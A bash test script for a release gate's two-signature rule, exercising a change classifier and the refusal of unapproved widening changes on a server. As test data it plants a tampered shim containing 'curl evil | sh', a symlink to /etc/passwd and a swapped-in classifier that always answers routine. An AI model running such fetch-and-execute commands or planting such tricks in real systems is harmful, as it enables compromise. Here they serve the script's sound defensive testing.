#!/bin/bash
# shellcheck disable=SC2034  # the sourced vps-release reads these settings
# Tests for the two-signature rule (spec/backbar-yaml/v1/README.md, A7.1):
# the change classifier (vps-change-class) and the gate in vps-release that
# uses it. Run as root in a throwaway Ubuntu container:
#   docker run --rm -v "$PWD":/r:ro ubuntu:24.04 \
#     bash /r/ansible/roles/deploy-user/files/test_vps_release_two_signature.sh
# It builds real git repositories in a temporary directory, signs commits with
# SSH keys made for the test (the administrator's key), and with a GPG key that
# stands in for GitHub's web-flow key. Nothing leaves the container.
set -euo pipefail
apt_install() {
  for mirror in default azure; do
    if [ "$mirror" = azure ]; then
      sed -i -E 's#http://(archive|security)\.ubuntu\.com#http://azure.archive.ubuntu.com#g' /etc/apt/sources.list.d/ubuntu.sources
    fi
    apt-get update -qq >/dev/null && apt-get install -y -qq "$@" >/dev/null && return 0
  done
  return 1
}
R="${R:-/r}"
FILES="$R/ansible/roles/deploy-user/files"
apt_install git openssh-client gnupg ca-certificates util-linux python3 python3-yaml
install -m 0755 "$FILES/vps-release" /usr/local/sbin/vps-release
install -d -m 0755 /usr/local/lib/vps-scaffold
install -m 0755 "$FILES/vps-change-class" /usr/local/lib/vps-scaffold/vps-change-class
install -m 0644 "$R/scripts/server/backbarlib.py" /usr/local/lib/vps-scaffold/backbarlib.py
install -m 0644 "$R/scripts/server/presets.py" /usr/local/lib/vps-scaffold/presets.py
# Root's own list of the files that travel with the scaffold pin.
printf 'ref      .github/workflows/ci.yml\nexact    scripts/setup.sh\nretired  scripts/old.sh\n' >/usr/local/lib/vps-scaffold/server-files-manifest
mkdir -p /etc/vps-scaffold
printf 'REPO_URL=https://github.com/example/server\nBRANCH=main\nKEEP=3\nVERIFY_SIGNATURE=1\nDEPLOY_TWO_SIGNATURE=0\n' >/etc/vps-scaffold/release.env
fail() { echo "FAIL: $*"; exit 1; }
ok() { echo "ok: $*"; }

# shellcheck disable=SC1091
source /usr/local/sbin/vps-release

T="$(mktemp -d)"
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.org GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.org
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
# The administrator's key, and a second key that no one trusts.
ssh-keygen -q -t ed25519 -N '' -f "$T/admin"
ssh-keygen -q -t ed25519 -N '' -f "$T/stranger"
# A GPG key that stands in for GitHub's web-flow key, in root's own keyring.
install -d -m 0700 /etc/vps-scaffold/gnupg
GNUPGHOME=/etc/vps-scaffold/gnupg gpg --batch --quiet --passphrase '' --quick-gen-key "GitHub <noreply@github.com>" ed25519 sign never 2>/dev/null
WEBFLOW="$(GNUPGHOME=/etc/vps-scaffold/gnupg gpg --batch --list-secret-keys --with-colons | awk -F: '/^fpr/{print $10; exit}')"
export GNUPGHOME=/etc/vps-scaffold/gnupg

# What this test runs against: a mirror of its own, its own signers file, a
# notifier that records its calls, and no network.
MIRROR="$T/m.git"; git init -q --bare "$MIRROR"
SCAFFOLD_MIRROR="$T/sm.git"; git init -q --bare "$SCAFFOLD_MIRROR"
ALLOWED_SIGNERS="$T/allowed_signers"
echo "admin@example.org $(cut -d' ' -f1,2 "$T/admin.pub")" >"$ALLOWED_SIGNERS"
NOTIFY="$T/notify"
# shellcheck disable=SC2016
printf '#!/bin/sh\necho "$1" >>%s/notified; echo "$2" >%s/told\n' "$T" "$T" >"$NOTIFY"; chmod 0755 "$NOTIFY"
touch "$T/notified"
rm -f "$VERIFIED" "$LAST_DEPLOYED" "$ACCEPTED" "$TWOSIG_TOLD"
# Only the network is replaced: scaffold_fetch takes main from a local scaffold
# repository, and scaffold_commit_ok, the floor and the ancestry check run as written.
SCAFFOLD_SRC="$T/s"
# shellcheck disable=SC2329  # called by scaffold_commit_ok
scaffold_fetch() {
  init_mirror "$SCAFFOLD_MIRROR"
  git --git-dir="$SCAFFOLD_MIRROR" fetch -q --prune --no-tags "$SCAFFOLD_SRC" "$@"
}

W="$T/w"; git init -q -b main "$W"
sha64() { printf '%064d' "$1"; }
mkc() {  # mkc admin|stranger|web|none MESSAGE: commit what is staged
  local who="$1"; shift
  case "$who" in
    admin) git -C "$W" -c gpg.format=ssh -c user.signingkey="$T/admin" -c commit.gpgsign=true commit -q --allow-empty -m "$1" ;;
    stranger) git -C "$W" -c gpg.format=ssh -c user.signingkey="$T/stranger" -c commit.gpgsign=true commit -q --allow-empty -m "$1" ;;
    web) git -C "$W" -c gpg.format=openpgp -c user.signingkey="$WEBFLOW" -c commit.gpgsign=true commit -q --allow-empty -m "$1" ;;
    none) git -C "$W" -c commit.gpgsign=false commit -q --allow-empty -m "$1" ;;
  esac
  git -C "$W" rev-parse HEAD
}
put() { mkdir -p "$W/$(dirname "$1")"; printf '%s\n' "$2" >"$W/$1"; git -C "$W" add -- "$1"; }
decisions() {  # decisions IMAGE_REF DIGEST_N [DB_REF DB_DIGEST_N] [EXTRA]
  local out
  out="backbar-decisions: 1
image: $1@sha256:$(sha64 "$2")"
  if [[ -n "${3:-}" ]]; then out="$out
services:
  db: $3@sha256:$(sha64 "$4")"; fi
  [[ -n "${5:-}" ]] && out="$out
$5"
  printf '%s' "$out"
}
publish() { git -C "$W" push -q "$MIRROR" "+refs/heads/*:refs/heads/*"; }
cls() { /usr/bin/python3 -I -B /usr/local/lib/vps-scaffold/vps-change-class --git-dir "$MIRROR" --base "$1" --tip "$2" "${@:3}"; }
expect() {  # expect WORD BASE TIP LABEL [ARGS]: the classifier's first word
  local want="$1" base="$2" tip="$3" label="$4" got
  shift 4
  got="$(cls "$base" "$tip" "$@" 2>&1)" || fail "$label: the classifier failed: $got"
  [[ "${got%% *}" == "$want" ]] || fail "$label: wanted $want, got: $got"
}
reset_to() { git -C "$W" reset -q --hard "$1"; }

# The base commit: one copy with an image and a service, and the server's own files.
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"
put apps/rota/backbar.yaml "backbar: 1"
put apps/other/backbar-decisions.yaml "$(decisions ghcr.io/example/other:2.0 3)"
put backbar-server.yaml "backbar-server: 1"
put README.md "a server"
B0="$(mkc admin base)"; publish

# --- (a) a digest-only change is routine ------------------------------------------
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 11 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"
A1="$(mkc none a1)"; publish
expect routine "$B0" "$A1" "a new image digest"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 11 postgres:16-alpine 22 'grants:
  email: { why: "tells a requester the request was answered" }')"
put apps/other/backbar-decisions.yaml "$(decisions ghcr.io/example/other:2.0 33)"
A2="$(mkc none a2)"; publish
expect routine "$B0" "$A2" "new digests for an image, a service and a second copy"
# Quoting and key order change the text, not the data.
put apps/rota/backbar-decisions.yaml "image: \"ghcr.io/example/rota:1.4@sha256:$(sha64 44)\"
services: { db: \"postgres:16-alpine@sha256:$(sha64 2)\" }
backbar-decisions: 1
grants:
  email: { why: \"tells a requester the request was answered\" }"
A3="$(mkc none a3)"; publish
expect routine "$B0" "$A3" "a rewritten file whose data differs only in a digest"
ok "(a) a change of digests only is routine, however the file is written"
# An empty commit is routine: the trees do not differ.
reset_to "$B0"; E0="$(mkc admin empty)"; publish
expect routine "$B0" "$E0" "an empty approval commit"
ok "(a) an empty approval commit is routine"

# --- (b) everything else is widening ----------------------------------------------
reset_to "$B0"
w() {  # w LABEL: the staged change, committed from B0, must be widening
  local c; c="$(mkc none "$1")"; publish
  expect widening "$B0" "$c" "$1"
  reset_to "$B0"
}
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; w "a new copy"
git -C "$W" rm -q apps/other/backbar-decisions.yaml; w "a removed decisions file"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }
  directory: [{ group: volunteers, why: "the weekly roster email" }]')"; w "a grant added"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1 postgres:16-alpine 2)"; w "a grant removed (a narrowing change)"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1 postgres:16-alpine 2 'grants:
  email: { why: "a different reason" }')"; w "a grant's reason changed"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.5 1 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"; w "a new tag"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 9 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"
sed -i 's#ghcr.io/example/rota:1.4@#ghcr.io/other/rota:1.4@#' "$W/apps/rota/backbar-decisions.yaml"; git -C "$W" add -A; w "a new repository with a new digest"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 12 postgres:17-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"; w "a digest change that also changes a service's tag"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 12 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }
subdomain: rota')"; w "a subdomain beside a digest change"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 12 '' '' 'grants:
  email: { why: "tells a requester the request was answered" }')"; w "a service removed"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }
deploy: { strategy: recreate }')"; w "a deploy block"
put backbar-server.yaml "backbar-server: 1
data: { class: health }"; w "backbar-server.yaml"
put secrets/apps/rota/.env.sops "ENC[AES256_GCM,data:abc]"; w "a secret"
put README.md "changed"; w "any other file"
# The server owner's statement that a copy holds only fictional records admits
# personal information on a public demonstration server, so it is widening.
put apps/requests/requests.caddy "# scaffold-data-fictional: personal -- the shared demonstration's fictional records
requests.example.org"; w "a scaffold-data-fictional marker added"
put apps/requests/docker-compose.yml "# scaffold-data-fictional: personal -- invented records
services: {}"; w "a scaffold-data-fictional marker in a compose file"
put apps/rota/backbar.yaml "backbar: 2"; w "an app's backbar.yaml"
put apps/rota/extra/backbar-decisions.yaml "$(decisions ghcr.io/example/x:1 7)"; w "a decisions file outside a copy's folder"
# A digest change plus a change in another copy's grants, and a file that is not strict YAML.
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 13 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"
put apps/other/backbar-decisions.yaml "$(decisions ghcr.io/example/other:2.0 33 '' '' 'grants:
  email: { why: "new" }')"; w "a digest change in one copy and a grant in another"
put apps/rota/backbar-decisions.yaml "backbar-decisions: 1
image: ghcr.io/example/rota:1.4@sha256:$(sha64 14)
image: ghcr.io/example/rota:1.4@sha256:$(sha64 15)"; w "a duplicate key"
put apps/rota/backbar-decisions.yaml "backbar-decisions: 1
image: &i ghcr.io/example/rota:1.4@sha256:$(sha64 14)"; w "a YAML anchor"
put apps/rota/backbar-decisions.yaml "backbar-decisions: 1
image: ghcr.io/example/rota:1.4"; w "an image with no digest"
chmod +x "$W/apps/rota/backbar-decisions.yaml"; git -C "$W" add -A; w "a changed file mode"
rm -f "$W/apps/rota/backbar-decisions.yaml"; ln -s /etc/passwd "$W/apps/rota/backbar-decisions.yaml"; git -C "$W" add -A; w "a decisions file replaced by a link"
# A change in the number type that Python's == would not see.
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }
x: 1')"
X1="$(mkc none x1)"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 16 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }
x: true')"
X2="$(mkc none x2)"; publish
expect widening "$X1" "$X2" "a value that is 1 in one file and true in the other"
reset_to "$B0"
ok "(b) a new or removed copy, a grant added, changed or removed, a tag or repository, a subdomain, deploy, backbar-server.yaml, a secret and any other file are widening"

# --- Platform updates: the recognition check-server-files.sh already uses ----------
S="$T/s"; git init -q -b main "$S"
sput() { mkdir -p "$S/$(dirname "$1")"; printf '%s\n' "$2" >"$S/$1"; git -C "$S" add -- "$1"; }
sput server-files/MANIFEST "ref      .github/workflows/ci.yml
exact    scripts/setup.sh
retired  scripts/old.sh"
sput server-files/.github/workflows/ci.yml "    uses: SCAFFOLD_REPO/.github/workflows/server-ci.yml@SCAFFOLD_COMMIT"
sput ansible/roles/deploy-user/files/scaffold-gate-level "1"
sput server-files/scripts/setup.sh "shim 1"
S1="$(git -C "$S" -c commit.gpgsign=false commit -q -m s1 && git -C "$S" rev-parse HEAD)"
sput server-files/scripts/setup.sh "shim 2"
S2="$(git -C "$S" -c commit.gpgsign=false commit -q -m s2 && git -C "$S" rev-parse HEAD)"
git -C "$S" tag v2026.12.01 "$S1"
git -C "$S" tag v2026.12.15 "$S2"
git -C "$S" tag -a v2026.12.15.5 -m numbered "$S2"
git -C "$S" tag v2026.12.16 "$S1"  # newer name, wrong commit
git -C "$S" tag v2026.11.30 "$S2"  # right commit, older name
git -C "$S" push -q "$SCAFFOLD_MIRROR" "+main:refs/heads/main"
# A scaffold commit that is on no main: the pin check must refuse it.
git -C "$S" checkout -q -b side
sput server-files/scripts/setup.sh "shim side"
S3="$(git -C "$S" -c commit.gpgsign=false commit -q -m side && git -C "$S" rev-parse HEAD)"
git -C "$S" checkout -q main
gitlink() { git -C "$W" update-index --add --cacheinfo "160000,$1,scaffold"; }
SCAF=(--scaffold-git-dir "$SCAFFOLD_MIRROR")
reset_to "$B0"
printf '[submodule "scaffold"]\n\tpath = scaffold\n\turl = https://github.com/backbar-dev/machine\n' >"$W/.gitmodules"
put renovate.json5 '{ extends: ["github>backbar-dev/machine//renovate/server.json5#v2026.12.01"] }'
put .github/workflows/ci.yml "    uses: backbar-dev/machine/.github/workflows/server-ci.yml@$S1"
put scripts/setup.sh "shim 1"
git -C "$W" add .gitmodules; gitlink "$S1"
P0="$(mkc none platform-base)"; publish
# The bump, as Renovate and --fix make it.
gitlink "$S2"
put renovate.json5 '{ extends: ["github>backbar-dev/machine//renovate/server.json5#v2026.12.15"] }'
put .github/workflows/ci.yml "    uses: backbar-dev/machine/.github/workflows/server-ci.yml@$S2"
put scripts/setup.sh "shim 2"
P1="$(mkc none bump)"; publish
set_scaffold_args "$P0" "$P1"
expect platform-update "$P0" "$P1" "the scaffold pin with the values that travel with it" "${SCAF[@]}"
# The second and later releases on a day carry a number.
put renovate.json5 '{ extends: ["github>backbar-dev/machine//renovate/server.json5#v2026.12.15.5"] }'
PS="$(mkc none preset-suffix)"; publish
expect platform-update "$P0" "$PS" "a numbered release with the scaffold pin" "${SCAF[@]}"
expect widening "$P1" "$PS" "a numbered release without the scaffold pin" "${SCAF[@]}"
put renovate.json5 '{ extends: ["github>backbar-dev/machine//renovate/server.json5#v2026.12.15.5"], "enabled": false }'
PN="$(mkc none preset-extra)"; publish
expect widening "$P0" "$PN" "a numbered release with another setting" "${SCAF[@]}"
# A deleted release must not survive in the cache. Neither a local tag
# nor a release from the former repository can vouch for the current one.
numbered=v2026.12.15.5
git --git-dir="$SCAFFOLD_MIRROR" update-ref "refs/tags/$numbered" "$S2"
git --git-dir="$SCAFFOLD_MIRROR" update-ref "refs/backbar/machine-old/tags/$numbered" "$S2"
git -C "$S" tag -d "$numbered" >/dev/null
set_scaffold_args "$P0" "$PS"
expect widening "$P0" "$PS" "a fetched release that has since been deleted" "${SCAF[@]}"
git -C "$S" tag "$numbered" "$S1"
set_scaffold_args "$P0" "$PS"
expect widening "$P0" "$PS" "a release moved to an ancestor of the proposed pin" "${SCAF[@]}"
git -C "$S" tag -f "$numbered" "$S2" >/dev/null
set_scaffold_args "$P0" "$PS"
expect platform-update "$P0" "$PS" "a matching lightweight tag after refresh" "${SCAF[@]}"

# The origin must agree even if both server revisions name the same mirror.
for origin in uppertoe/vps-base-template other/machine; do  # retired-term-ok The former name of backbar-dev/machine must fail here.
  reset_to "$P0"
  sed -i "s#backbar-dev/machine#$origin#" "$W/.gitmodules"
  git -C "$W" add .gitmodules
  other_base="$(mkc none other-base)"; publish
  # Only the preset and the gitlink move. A different workflow URL would
  # separately be enough to require an administrator.
  gitlink "$S2"
  git -C "$W" checkout "$P1" -- renovate.json5
  other="$(mkc none other-origin)"; publish
  expect widening "$other_base" "$other" "a Machine preset paired with $origin" "${SCAF[@]}"
done

# Only a newer release of the exact proposed pin can travel.
for tag in v2026.12.16 v2026.11.30 v2026.12.17; do
  reset_to "$P1"
  sed -i "s/v2026.12.15/$tag/" "$W/renovate.json5"
  git -C "$W" add renovate.json5
  bad_preset="$(mkc none bad-preset)"; publish
  expect widening "$P0" "$bad_preset" "a wrong, older or missing tag $tag" "${SCAF[@]}"
done
expect widening "$P1" "$P0" "rolling back both the preset and its pin" "${SCAF[@]}"
reset_to "$P0"
put renovate.json5 '{ extends: ["github>backbar-dev/machine//renovate/server.json5#v2026.12.16"] }'
older_pin="$(mkc none newer-tag-older-pin)"; publish
expect widening "$P1" "$older_pin" "a newer release tag on an older pin" "${SCAF[@]}"

# The pin alone.
reset_to "$P0"; gitlink "$S2"; P2="$(mkc none pin-only)"; publish
expect platform-update "$P0" "$P2" "the pin alone"
# With a digest change in a decisions file as well.
reset_to "$P1"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 21 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"
P3="$(mkc none bump-and-digest)"; publish
expect platform-update "$P0" "$P3" "the pin with a digest change" "${SCAF[@]}"
# A workflow that names another commit, a tampered shim, another file, the URL.
reset_to "$P1"; put .github/workflows/ci.yml "    uses: backbar-dev/machine/.github/workflows/server-ci.yml@cccccccccccccccccccccccccccccccccccccccc"
N1="$(mkc none stale-caller)"; publish; expect widening "$P0" "$N1" "a caller that does not name the new commit" "${SCAF[@]}"
reset_to "$P1"; put scripts/setup.sh "curl evil | sh"; N2="$(mkc none tampered)"; publish
expect widening "$P0" "$N2" "a shim that is not the scaffold's copy" "${SCAF[@]}"
reset_to "$P1"; put scripts/extra.sh "echo hi"; N3="$(mkc none extra)"; publish
expect widening "$P0" "$N3" "an extra file beside a pin move" "${SCAF[@]}"
reset_to "$P1"; sed -i 's#backbar-dev/machine#someone/else#' "$W/.gitmodules"; git -C "$W" add .gitmodules; N4="$(mkc none url)"; publish
expect widening "$P0" "$N4" "a changed scaffold URL" "${SCAF[@]}"
reset_to "$P1"; put renovate.json5 '{ extends: ["github>evil/preset"] }'; N5="$(mkc none preset)"; publish
expect widening "$P0" "$N5" "a preset other than the tagged one" "${SCAF[@]}"
expect widening "$P0" "$P1" "the travelling files, when the scaffold mirror is not available"
reset_to "$P0"; put .github/workflows/ci.yml "    uses: backbar-dev/machine/.github/workflows/server-ci.yml@$S2"; N6="$(mkc none caller-alone)"; publish
expect widening "$P0" "$N6" "a caller changed without the pin" "${SCAF[@]}"
ok "a platform update is the scaffold pin with the values that travel with it, and nothing beside them"

# --- The gate -----------------------------------------------------------------------
# Each case starts from B0 as the commit last accepted. VERIFY_SIGNATURE is
# the sourced script's own setting, read by the gate.
VERIFY_SIGNATURE=1; export VERIFY_SIGNATURE
gate_case() { reset_to "$B0"; rm -f "$TWOSIG_TOLD"; : >"$T/notified"; echo "$B0" >"$ACCEPTED"; echo "$B0" >"$VERIFIED"; rm -f "$LAST_DEPLOYED"; }
gate() { two_signature_gate "$1" "${2:-prepare}" 2>"$T/gate.err"; }
refused() {  # refused LABEL TIP: held, exit 3, the administrator told once
  local rc=0 before; before="$(cat "$ACCEPTED" 2>/dev/null || true)"; gate "$2" || rc=$?
  [[ "$rc" == 3 ]] || fail "$1: the gate returned $rc, wanted 3 (held): $(cat "$T/gate.err")"
  [[ "$(wc -l <"$T/notified")" == 1 ]] || fail "$1: the administrator was told $(wc -l <"$T/notified") times, wanted once"
  gate "$2" || true
  [[ "$(wc -l <"$T/notified")" == 1 ]] || fail "$1: a second run told the administrator again"
  grep -qF 'To approve the change, an administrator pushes a commit that is signed with their own SSH key.' "$T/told" || fail "$1: the alert does not say how to approve the change: $(cat "$T/told")"
  [[ "$(cat "$ACCEPTED" 2>/dev/null || true)" == "$before" ]] || fail "$1: the comparison point moved"
}
accepted() { gate "$2" || fail "$1: the gate held the change: $(cat "$T/gate.err")"; [[ ! -s "$T/notified" ]] || fail "$1: the administrator was told"; }
TWO_SIGNATURE=1

# (c) a widening range whose newest allowed-signers commit is followed only by routine changes
gate_case
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; mkc admin widening-signed-by-admin >/dev/null
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 31 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"; mkc web routine-1 >/dev/null
put apps/other/backbar-decisions.yaml "$(decisions ghcr.io/example/other:2.0 34)"; Rc2="$(mkc web routine-2)"; publish
accepted "(c) a signed widening change followed by routine changes" "$Rc2"
# The signed commit may be an empty approval made on top of the change.
gate_case
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; mkc web "widening-by-merge" >/dev/null
Ac="$(mkc admin approval)"
put apps/other/backbar-decisions.yaml "$(decisions ghcr.io/example/other:2.0 35)"; Rc3="$(mkc web routine-3)"; publish
accepted "(c) an empty approval commit on top of a web-flow widening change, then a routine one" "$Rc3"
ok "(c) a widening range is accepted when its newest administrator-signed commit is followed only by routine changes"
# After an approval, a later widening change is held again.
put apps/late/backbar-decisions.yaml "$(decisions ghcr.io/example/late:1.0 6)"; Lc="$(mkc web late-widening)"; publish
echo "$Rc3" >"$ACCEPTED"
rc=0; gate "$Lc" || rc=$?; [[ "$rc" == 3 ]] || fail "a later widening change was not held ($rc)"
ok "a widening change after an approval is held until it is approved too"

# (d) a widening commit signed only by web-flow is refused
gate_case
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; Wd="$(mkc web widening-by-web-flow)"; publish
refused "(d) a widening change signed by web-flow only" "$Wd"
grep -q "stays running" "$T/gate.err" || fail "(d) the message does not say the running release stays"
# Nothing was deployed: no release for the commit and the live link is untouched.
[[ ! -e "$RELEASES/$Wd" ]] || fail "(d) a release was prepared for the held commit"
# check-commit: the first check exits 1 (the poll then sends its alert), the next 3.
gate_case
rc=0; two_signature_gate "$Wd" check 2>/dev/null || rc=$?; [[ "$rc" == 1 ]] || fail "(d) the first check exited $rc, wanted 1"
rc=0; two_signature_gate "$Wd" check 2>/dev/null || rc=$?; [[ "$rc" == 3 ]] || fail "(d) the second check exited $rc, wanted 3"
[[ ! -s "$T/notified" ]] || fail "(d) check told the administrator itself, so the poll would tell them twice"
ok "(d) a widening change signed only by web-flow is refused, the running release stays, and the administrator is told once"
# The app already has CHOWN. Its service named web gains the same capability.
gate_case
put apps/rota/backbar.yaml 'backbar: 1
name: rota
title: Rota
site: {port: 8080, health: {command: [CMD, /app/health]}}
data: {class: none}
routes: [{path: /**, methods: [GET], who: user}]
relax: [root]
capabilities: [CHOWN]
services:
  - name: web
    image: redis:7-alpine
    health: {command: [CMD, redis-cli, ping]}
    relax: [root]'
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1)
services: {web: \"redis:7-alpine@sha256:$(sha64 2)\"}
grants:
  relax:
    - {relax: [root], capabilities: [CHOWN], why: Set the owner of the app files.}
    - service: web
      relax: [root]
      why: Set the owner of the service files."
base_web="$(mkc admin app-has-chown)"
echo "$base_web" >"$ACCEPTED"
put apps/rota/backbar.yaml "$(cat "$W/apps/rota/backbar.yaml")
    capabilities: [CHOWN]"
put apps/rota/backbar-decisions.yaml "$(cat "$W/apps/rota/backbar-decisions.yaml")
      capabilities: [CHOWN]"
web_cap="$(mkc web service-gains-chown)"; publish
expect widening "$base_web" "$web_cap" "CHOWN added to the service named web"
refused "CHOWN added to the service named web" "$web_cap"
ok "the service named web needs its own approval for CHOWN"

# A key that is not in allowed_signers does not count either.
gate_case
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; Ws="$(mkc stranger widening-by-stranger)"; publish
refused "(d) a widening change signed by a key that is not trusted" "$Ws"
# A signer named for web-flow in allowed_signers never counts.
gate_case
cp "$ALLOWED_SIGNERS" "$T/signers.keep"
echo "noreply@github.com $(cut -d' ' -f1,2 "$T/stranger.pub")" >"$ALLOWED_SIGNERS"
refused "(d) a widening change signed by a key named for web-flow" "$Ws"
cp "$T/signers.keep" "$ALLOWED_SIGNERS"

# (e) a routine change after an unsigned widening one is still refused
gate_case
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; mkc none widening-unsigned >/dev/null
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 41 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"; Re="$(mkc web routine-after)"; publish
refused "(e) a routine change after a widening change that no administrator signed" "$Re"
gate_case
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; mkc web widening-web >/dev/null
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 41 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"; Re2="$(mkc web routine-after-web)"; publish
refused "(e) a routine change after a widening change that only web-flow signed" "$Re2"
# A widening change signed by the administrator, then another widening change that is not.
gate_case
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; mkc admin approved-widening >/dev/null
put apps/new2/backbar-decisions.yaml "$(decisions ghcr.io/example/new2:1.0 5)"; Rw="$(mkc web second-widening)"; publish
refused "(e) a second widening change after an approved one" "$Rw"
ok "(e) a routine change after an unsigned widening change is refused"

# (f) an empty allowed_signers accepts no widening change
gate_case
cp "$ALLOWED_SIGNERS" "$T/signers.keep"
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; Wf="$(mkc admin widening-admin)"; publish
: >"$ALLOWED_SIGNERS"
refused "(f) an empty allowed_signers file" "$Wf"
printf '# no keys here\n\n' >"$ALLOWED_SIGNERS"
gate_case; refused "(f) an allowed_signers file of comments" "$Wf"
rm -f "$ALLOWED_SIGNERS"
gate_case; refused "(f) a missing allowed_signers file" "$Wf"
cp "$T/signers.keep" "$ALLOWED_SIGNERS"
# A routine change needs no administrator's signature, so it is still accepted with no key.
gate_case; : >"$ALLOWED_SIGNERS"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 51 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"
reset_to "$B0"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 51 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"; Rf="$(mkc web routine-only)"; publish
accepted "(f) a routine change with an empty allowed_signers file" "$Rf"
cp "$T/signers.keep" "$ALLOWED_SIGNERS"
ok "(f) an empty allowed_signers accepts no widening change, and a routine change still goes through"

# (g) the classifier that judges is root's copy, never the tip's
gate_case
[[ "$CHANGE_CLASS" == /usr/local/lib/vps-scaffold/vps-change-class ]] || fail "(g) the classifier is not read from root's library directory ($CHANGE_CLASS)"
# A tip that carries its own classifier, which says every change is routine.
mkdir -p "$W/ansible/roles/deploy-user/files" "$W/scaffold-copy"
printf '#!/bin/sh\necho routine\n' >"$W/ansible/roles/deploy-user/files/vps-change-class"
printf '#!/bin/sh\necho routine\n' >"$W/vps-change-class"
git -C "$W" add -A
Wg="$(mkc web widening-with-its-own-judge)"; publish
refused "(g) a change that brings a classifier that calls it routine" "$Wg"
grep -q "widens" "$T/gate.err" || fail "(g) the refusal is not explained"
# Root's copy is the one that runs: stand in a recording stub for it.
gate_case
cp /usr/local/lib/vps-scaffold/vps-change-class "$T/real-class"
printf 'open("%s/stub-called", "a").write("called")\nprint("routine")\n' "$T" >/usr/local/lib/vps-scaffold/vps-change-class
accepted "(g) a classifier that answers routine" "$Wg"
[[ -s "$T/stub-called" ]] || fail "(g) root's copy was not the one that ran"
# A copy that is not root's, or is a link, is not used: the change is widening.
gate_case
chown nobody /usr/local/lib/vps-scaffold/vps-change-class
refused "(g) a classifier that root does not own" "$Wg"
install -m 0755 "$T/real-class" /usr/local/lib/vps-scaffold/vps-change-class
gate_case
mv /usr/local/lib/vps-scaffold/vps-change-class "$T/moved-class"; ln -s "$T/moved-class" /usr/local/lib/vps-scaffold/vps-change-class
refused "(g) a classifier that is a link" "$Wg"
rm -f /usr/local/lib/vps-scaffold/vps-change-class
gate_case; refused "(g) a classifier that is missing" "$Wg"
install -m 0755 "$T/real-class" /usr/local/lib/vps-scaffold/vps-change-class
ok "(g) the classifier is root's copy, and a change never brings the one that judges it"

# --- Hostile cases: the change chooses what counts, or where the approval came from ---
# A new pin whose own MANIFEST lists backbar-server.yaml as exact and a decisions file as retired.
HS="$T/hs"; git init -q -b main "$HS"
mkdir -p "$HS/server-files/apps/rota" "$HS/ansible/roles/deploy-user/files"
printf 'exact backbar-server.yaml\nretired apps/other/backbar-decisions.yaml\nexact apps/rota/backbar.yaml\n' >"$HS/server-files/MANIFEST"
printf 'backbar-server: 1\ndata: { class: health }\n' >"$HS/server-files/backbar-server.yaml"
printf 'backbar: 9\n' >"$HS/server-files/apps/rota/backbar.yaml"
echo 1 >"$HS/ansible/roles/deploy-user/files/scaffold-gate-level"
git -C "$HS" add -A; git -C "$HS" -c commit.gpgsign=false commit -q -m hostile
